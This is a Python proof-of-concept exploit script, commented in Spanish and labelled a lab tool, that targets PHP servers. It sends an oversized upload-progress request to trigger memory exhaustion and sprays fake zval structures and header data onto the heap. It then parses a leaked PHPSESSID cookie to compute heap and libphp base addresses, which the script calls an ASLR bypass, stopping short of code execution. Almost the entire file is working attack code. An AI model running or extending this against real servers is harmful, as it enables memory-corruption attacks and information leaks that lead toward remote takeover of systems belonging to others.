#!/usr/bin/env python3
"""
PHP2SHELL Lab PoC - Combined OOM Trigger, Heap Spray & Cookie Parser (without RCE)
For isolated local lab analysis only.
"""

import re
import socket
import ssl
import sys
from urllib.parse import unquote_to_bytes, urlparse

# Ajustar según el binario y la compilación bajo análisis en el laboratorio
DTOR_OFFSET = 0x1234


def open_connection(parsed):
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)

    if parsed.scheme == "https":
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(socket.socket(socket.AF_INET, socket.SOCK_STREAM))
    else:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    sock.settimeout(10)
    sock.connect((host, port))
    return sock


def build_zval_mimic_payload() -> bytes:
    """
    Construye una secuencia de 16 bytes repetidos que imita el layout de un
    _zval_struct de 64 bits (8 bytes de valor + 8 bytes de metadatos/flags).
    """
    fake_value = b"\xef\xbe\xad\xde\x00\x00\x00\x00"
    fake_u1_u2 = b"\x07\x00\x00\x00\x01\x00\x00\x00"
    zval_entry = fake_value + fake_u1_u2
    return zval_entry * 256


def send_oom_trigger(target_url: str, payload_size: int = 32 * 1024 * 1024):
    parsed = urlparse(target_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    path = parsed.path or "/"

    boundary = "----------------LabBoundary7MA4YWxkTrZu0gW"

    body_part1 = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n'
        f"{'A' * 4096}\r\n"
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="test.bin"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode("latin1")

    filler = b"A" * payload_size
    body_part2 = f"\r\n--{boundary}--\r\n".encode("latin1")
    content_length = len(body_part1) + len(filler) + len(body_part2)

    http_request = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        f"Connection: keep-alive\r\n"
        f"Cookie: PHPSESSID=lab_session_01\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {content_length}\r\n\r\n"
    ).encode("latin1") + body_part1 + filler + body_part2

    print(f"Conectando a {host}:{port} para enviar disparador de memoria...")
    sock = open_connection(parsed)
    sock.sendall(http_request)

    raw_response = bytearray()
    while True:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            raw_response.extend(chunk)
            # Si la respuesta ya llegó completa y el servidor mantiene "Keep-Alive" sin cerrar,
            # una breve pausa o timeout evita quedar colgado esperando más bytes.
            if len(chunk) < 4096:
                break
        except socket.timeout:
            break

    print(f"Respuesta inicial recibida ({len(raw_response)} bytes).")
    print("--- RAW BYTES ---")
    print(bytes(raw_response))
    print("--- DECODED (LATIN1) ---")
    print(raw_response.decode("latin1", errors="replace"))

    return sock


def send_zval_spray(target_url: str):
    parsed = urlparse(target_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    path = parsed.path or "/"

    payload = build_zval_mimic_payload()
    boundary = "----------------LabBoundaryZvalSpray"

    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="data_stream"; filename="spray.bin"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode("latin1") + payload + f"\r\n--{boundary}--\r\n".encode("latin1")

    http_request = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        f"Connection: close\r\n"
        f"Cookie: PHPSESSID=lab_session_01\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {len(body)}\r\n\r\n"
    ).encode("latin1") + body

    print(f"Enviando bloque de prueba estructurado a {host}:{port}...")
    sock = open_connection(parsed)
    sock.sendall(http_request)
    response = sock.recv(4096)
    print(f"Respuesta tras envío estructurado ({len(response)} bytes).")
    sock.close()


def chunk_base_from_cookie(raw: bytes) -> int:
    # Alinea a límite de 2 MB (0x200000) el primer puntero de 64 bits
    p = int.from_bytes(raw[0:8], "little")
    return p & ~0x1FFFFF


def libphp_base_from_cookie(raw: bytes, dtor_offset: int = DTOR_OFFSET) -> int:
    if len(raw) < 16:
        return 0
    p = int.from_bytes(raw[8:16], "little")
    if (p & 0xFFF) != (dtor_offset & 0xFFF):
        return 0
    return p - dtor_offset


def perform_heap_spray_and_leak(target_url: str, active_socket):
    parsed = urlparse(target_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    path = parsed.path or "/"

    spray_payload = b"CCCC" * 1024

    http_get_request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        f"Connection: close\r\n"
        f"Cookie: PHPSESSID=lab_session_01\r\n"
        f"X-Spray-Data: {spray_payload.decode('latin1')}\r\n\r\n"
    ).encode("latin1")

    print("Reutilizando socket persistente para lectura de respuesta y análisis de cookie...")
    try:
        active_socket.sendall(http_get_request)

        response_data = bytearray()
        while True:
            try:
                chunk = active_socket.recv(4096)
                if not chunk:
                    break
                response_data.extend(chunk)
            except socket.timeout:
                break

        print(f"Respuesta completa recibida ({len(response_data)} bytes).")

        text_response = response_data.decode("latin1", errors="ignore")
        cookie_match = re.search(
            r"Set-Cookie:\s*PHPSESSID=([^;\r\n]+)",
            text_response,
            re.IGNORECASE,
        )

        if cookie_match:
            encoded_sess_val = cookie_match.group(1).strip()
            raw_leaked_bytes = unquote_to_bytes(encoded_sess_val)
            print(
                f"Valor de PHPSESSID decodificado ({len(raw_leaked_bytes)} bytes)."
            )

            if len(raw_leaked_bytes) >= 16:
                c_base = chunk_base_from_cookie(raw_leaked_bytes)
                php_base = libphp_base_from_cookie(raw_leaked_bytes)

                print(f"Chunk Base (Heap Aligned): 0x{c_base:x}")
                if php_base != 0:
                    print(
                        f"Dirección base de libphp calculada (bypass de ASLR): 0x{php_base:x}"
                    )
                else:
                    print(
                        "Puntero extraído, pero el offset del destructor no coincide con el esperado."
                    )
            else:
                print("El payload filtrado en la cookie es menor a 16 bytes.")
        else:
            print("El worker no devolvió una cabecera Set-Cookie válida para análisis.")

    except Exception as exc:
        print(f"Error durante la interacción con el socket: {exc}")
    finally:
        active_socket.close()
        print("Conexión cerrada.")


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080/index.php"
    sock = send_oom_trigger(target)
    send_zval_spray(target)
    perform_heap_spray_and_leak(target, sock)